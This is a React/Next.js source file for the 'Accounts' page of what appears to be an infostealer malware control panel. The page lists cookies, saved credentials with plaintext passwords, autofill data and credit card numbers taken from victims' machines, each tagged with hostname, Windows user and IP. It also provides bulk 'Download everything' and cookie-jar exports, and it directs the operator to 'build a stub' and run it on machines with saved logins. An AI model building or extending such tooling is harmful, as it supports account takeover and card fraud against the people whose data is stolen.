import Link from "next/link";
import { Cookie, CreditCard, Download, KeyRound, Lock, Users, FormInput } from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { EmptyState } from "@/components/ui/empty-state";
import { CopyText } from "@/components/shared/copy-text";
import { cn, formatDate } from "@/lib/utils";
import { fakeCookies, isMasked } from "@/lib/visibility";
import { dataOwnerId } from "@/lib/operator";

export const metadata = { title: "Accounts" };
export const dynamic = "force-dynamic";

/** Agents re-send a profile on every cycle â€“ collapse to the newest row per cookie/login. */
function dedupe<T extends { data: unknown }>(rows: T[]): T[] {
  const seen = new Set<string>();
  return rows.filter((row) => {
    const d = row.data as Record<string, unknown>;
    const key = [d.domain, d.name, d.url, d.field, d.number, d.value].join("|").toLowerCase();
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
}

const TABS = [
  { key: "cookies", label: "Cookies", icon: Cookie },
  { key: "passwords", label: "Credentials", icon: KeyRound },
  { key: "autofills", label: "Autofills", icon: FormInput },
  { key: "creditcards", label: "Cards", icon: CreditCard },
] as const;

export default async function AccountsPage({
  searchParams,
}: {
  searchParams: Promise<{ tab?: string; q?: string }>;
}) {
  const user = await requireUser();
  const masked = isMasked(user);
  const ownerId = await dataOwnerId();
  const params = await searchParams;
  const tab = masked
    ? "cookies"
    : TABS.some((t) => t.key === params.tab)
      ? params.tab!
      : "cookies";
  const search = (params.q ?? "").trim();

  const [logs, counts] = await Promise.all([
    db.logEntry.findMany({
      where: {
        ownerId,
        category: tab,
        ...(search
          ? {
              OR: [
                { session: { hostname: { contains: search, mode: "insensitive" } } },
                { session: { user: { contains: search, mode: "insensitive" } } },
              ],
            }
          : {}),
      },
      include: { session: { select: { id: true, hostname: true, user: true, ip: true } } },
      orderBy: { createdAt: "desc" },
      take: masked ? 5 : 100,
    }),
    db.logEntry.groupBy({ by: ["category"], where: { ownerId }, _count: { _all: true } }),
  ]);
  const countMap = new Map(counts.map((c) => [c.category, c._count._all]));

  const displayLogs =
    masked && logs.length === 0
      ? fakeCookies(user.id).slice(0, 5).map((c, i) => ({
          id: `preview-${i}`,
          data: c as unknown as Record<string, string>,
          createdAt: new Date(Date.now() - i * 3600000),
          session: { id: "preview", hostname: "PENDING", user: "â€”", ip: "â€”" },
        }))
      : dedupe(logs);

  return (
    <div className="mx-auto max-w-[1300px]">
      <div className="flex flex-wrap items-start justify-between gap-3">
        <div>
          <div className="mb-2 flex items-center gap-2 text-[10.5px] font-semibold uppercase tracking-[0.16em] text-faint">
            <Users className="size-3.5 text-emerald" /> Captured identity
          </div>
          <h1 className="text-[28px] font-bold tracking-[-0.03em] sm:text-h1">Accounts</h1>
          <p className="mt-2 text-[12.5px] text-muted">
            Cookie jars, credentials and autofill data from your fleet.
          </p>
        </div>
        {!masked ? (
          <div className="flex gap-2">
            <Button asChild variant="primary" size="sm">
              <a href="/api/export/all">
                <Download className="size-3.5" /> Download everything
              </a>
            </Button>
            <Button asChild variant="secondary" size="sm">
              <a href="/api/cookies/export">
                <Download className="size-3.5" /> Cookie jar
              </a>
            </Button>
          </div>
        ) : (
          <Button asChild variant="secondary" size="sm">
            <a href="/api/export/all">
              <Download className="size-3.5" /> My cookies
            </a>
          </Button>
        )}
      </div>

      {masked ? (
        <div className="mt-4 flex items-center gap-2 rounded-card border border-emerald/20 bg-emerald/[0.05] px-3.5 py-2.5 text-[10.5px] text-emerald">
          <Lock className="size-3.5" /> You see the five newest cookies. Credentials, cards and
          autofills stay operator-only.
        </div>
      ) : null}

      <div className="my-3 flex flex-wrap gap-1.5">
        {TABS.map((t) => {
          const locked = masked && t.key !== "cookies";
          return (
            <Link
              key={t.key}
              href={`/accounts?tab=${t.key}`}
              className={cn(
                "flex h-8 items-center gap-1.5 rounded-full border px-3 text-[11px] font-medium",
                tab === t.key
                  ? "border-emerald/35 bg-emerald/10 text-emerald"
                  : "border-border bg-card text-muted hover:text-ink",
                locked && "opacity-55",
              )}
            >
              {locked ? <Lock className="size-2.5" /> : <t.icon className="size-3" />} {t.label}
              <span className="rounded-full bg-black/20 px-1.5 text-[9px]">
                {masked ? (locked ? "ðŸ”’" : 5) : (countMap.get(t.key) ?? 0)}
              </span>
            </Link>
          );
        })}
      </div>

      {!masked ? (
        <form className="mb-3 flex gap-2 rounded-card border border-border bg-card p-2">
          <input type="hidden" name="tab" value={tab} />
          <input name="q" defaultValue={search} placeholder="Search hostname or Windows userâ€¦" className="field h-8 flex-1" />
          <Button type="submit" variant="secondary" size="sm">Search</Button>
          {search ? <Button asChild variant="ghost" size="sm"><Link href={`/accounts?tab=${tab}`}>Reset</Link></Button> : null}
        </form>
      ) : null}

      <div className="overflow-hidden rounded-card border border-border bg-card">
        <div className="flex items-center justify-between border-b border-border px-4 py-2.5">
          <h2 className="text-[10px] font-semibold uppercase tracking-[0.12em] text-muted">
            {TABS.find((t) => t.key === tab)?.label}
          </h2>
          <Badge variant="outline">{displayLogs.length} shown</Badge>
        </div>
        {displayLogs.length === 0 ? (
          <EmptyState
            icon={TABS.find((t) => t.key === tab)?.icon ?? Users}
            title="No accounts to show."
            description="Enable browser extraction, build a stub and run it on a machine with saved logins."
            action="Build"
            href="/build"
          />
        ) : (
          <div className="overflow-x-auto">
            <table className="table-dense w-full min-w-[780px]">
              <thead>
                <tr>
                  <th>Client</th>
                  <th>{tab === "cookies" ? "Domain / Cookie" : tab === "autofills" ? "Field / Value" : tab === "creditcards" ? "Card" : "URL / Login"}</th>
                  <th>{tab === "cookies" ? "Value" : tab === "passwords" ? "Password" : "Browser"}</th>
                  <th>IP</th>
                  <th>Time</th>
                  <th className="text-right">Copy</th>
                </tr>
              </thead>
              <tbody>
                {displayLogs.map((log) => {
                  const d = log.data as Record<string, string>;
                  return (
                    <tr key={log.id}>
                      <td>
                        <div className="font-medium text-[11px]">{log.session.hostname}</div>
                        <div className="text-[9px] text-faint">{log.session.user}</div>
                      </td>
                      <td>
                        <div className="max-w-[260px] truncate text-[11px]">
                          {tab === "cookies" ? `${d.domain} Â· ${d.name}` : tab === "autofills" ? `${d.field} Â· ${d.value}` : tab === "creditcards" ? `${d.brand} Â· ${d.number}` : d.url}
                        </div>
                        {tab === "cookies" ? (
                          <div className="flex items-center gap-1.5 text-[9.5px] text-faint">
                            <Badge variant="outline" className="normal-case">{d.browser}</Badge>
                            {masked ? <Badge variant="emerald">preview</Badge> : null}
                          </div>
                        ) : null}
                        {tab === "passwords" ? <div className="truncate text-[9.5px] text-faint">{d.username || "no username"}</div> : null}
                        {tab === "creditcards" ? <div className="text-[9.5px] text-faint">{d.holder} Â· {d.expiry}</div> : null}
                      </td>
                      <td>
                        <span className="block max-w-[200px] truncate font-mono text-[10px] text-muted">
                          {tab === "cookies" ? d.value : tab === "passwords" ? d.password : d.browser}
                        </span>
                      </td>
                      <td className="font-mono text-[10px] text-muted">{log.session.ip}</td>
                      <td className="whitespace-nowrap text-[9.5px] text-faint">{formatDate(log.createdAt)}</td>
                      <td>
                        <div className="flex justify-end gap-1">
                          <CopyText value={JSON.stringify(d, null, 2)} label="Copy entry" />
                          {tab === "cookies" ? (
                            <Button asChild variant="ghost" size="icon-sm" title="Download cookie jar">
                              <a href={`/api/cookies/export?session=${log.session.id}`}>
                                <Download />
                              </a>
                            </Button>
                          ) : null}
                        </div>
                      </td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        )}
      </div>
    </div>
  );
}
